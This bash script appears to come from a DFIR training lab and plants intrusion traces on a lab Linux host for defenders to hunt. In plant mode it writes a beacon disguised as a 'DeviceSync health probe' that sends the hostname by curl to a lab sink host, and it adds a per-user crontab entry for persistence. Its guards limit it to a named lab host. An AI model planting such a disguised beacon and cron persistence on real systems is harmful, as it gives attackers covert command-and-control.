#!/bin/bash
# L3-04 : DFIR at enterprise scale
# TRACE-ONLY seed for the Linux side of the scenario (chapter section 4). LAB corp.internal ONLY.
#
# Like the Windows L3-04-Invoke-IncidentSeed.ps1, this does NOT move laterally and does NOT deliver a payload.
# Run it ON the host you want to leave traces on (SRV-LNX01 10.10.10.30). It plants the same artifacts a real
# intrusion would have left, so the hunt has something to find. Design choice (chapter section 4.1): a defender
# needs the traces, not an attack tool. Not simulated: real SSH tunnelling to the attacker, credential theft.
#
# The "beacon" is a tiny shell script that sleeps 1-60 s and sends ONE HTTPS GET with curl to sync.l304lab.test,
# resolved only through DC01 to 10.10.99.5 (L2-05-lab-sink.py https). Nothing is executed from the answer.
# Persistence is a per-user crontab entry (not root): the story is that the attacker landed as 'deploy'.
#
# Usage (as the deploy user, NOT root, so it lands in deploy's crontab and ~/.config):
#   bash L3-04-incident-seed-linux.sh plant
#   bash L3-04-incident-seed-linux.sh reveal
#   bash L3-04-incident-seed-linux.sh remove
# NOT executed in the writing environment. Snapshot first.

set -euo pipefail
ACT="${1:-}"
DOMAIN=corp.internal
DNS=10.10.10.10
FQDN=sync.l304lab.test
BDIR="$HOME/.config/devsync"
BEACON="$BDIR/devsync.sh"
STATE="$BDIR/.seed-state"
MARK="# L304-DEVSYNC"

die()  { echo "ERROR: $*" >&2; exit 1; }

# guards
[ "$(hostname -s)" = "srv-lnx01" ] || die "host $(hostname -s) is not srv-lnx01. LAB ONLY."
grep -qx "corp.internal" /etc/krb5.conf 2>/dev/null || domainname 2>/dev/null | grep -qi corp || true
[ "$(id -u)" -ne 0 ] || die "run as the 'deploy' user, not root (the trace must land in a user crontab)"

case "$ACT" in
  plant)
    RES=$(getent hosts "$FQDN" | awk '{print $1}' | head -n1)
    echo "$RES" | grep -Eq '^10\.10\.99\.[0-9]+$' || die "$FQDN resolves to '$RES', not 10.10.99.0/24 (refusing)"
    command -v curl >/dev/null || die "curl not found"
    mkdir -p "$BDIR"
    cat > "$BEACON" <<EOF
#!/bin/sh
# DeviceSync health probe 2.1
sleep \$(( \$(od -An -N1 -tu1 /dev/urandom) % 60 + 1 ))
curl -sk -A "DeviceSync/2.1 (+health)" -o /dev/null --max-time 15 "https://$FQDN/v1/poll?h=\$(hostname)"
EOF
    chmod 700 "$BEACON"
    SHA=$(sha256sum "$BEACON" | awk '{print $1}')
    # per-user cron, every 10 minutes, tagged so remove is exact
    ( crontab -l 2>/dev/null | grep -v "$MARK" ; echo "*/10 * * * * $BEACON $MARK" ) | crontab -
    { echo "planted_utc=$(date -u +%Y-%m-%dT%H:%M:%SZ)"; echo "beacon=$BEACON"; echo "sha256=$SHA"; echo "fqdn=$FQDN"; } > "$STATE"
    logger -t L304Seed "L3-04: planted devsync beacon on $(hostname -s) as $(id -un), sha256 $SHA"
    echo "Planted $BEACON (sha256 $SHA) and a */10 crontab entry for $(id -un)."
    echo "ATT&CK: T1053.003, T1071.001, T1573 (v20.1). Make sure the Kali sink answers $FQDN."
    ;;
  reveal)
    [ -f "$STATE" ] && cat "$STATE" || echo "no seed state on $(hostname -s) for $(id -un)"
    crontab -l 2>/dev/null | grep "$MARK" || true
    ;;
  remove)
    crontab -l 2>/dev/null | grep -v "$MARK" | crontab - || true
    [ -d "$BDIR" ] && rm -rf "$BDIR"
    logger -t L304Seed "L3-04: removed devsync beacon on $(hostname -s) as $(id -un)"
    echo "Removed beacon and crontab entry for $(id -un)."
    ;;
  *) sed -n '2,20p' "$0"; exit 1;;
esac
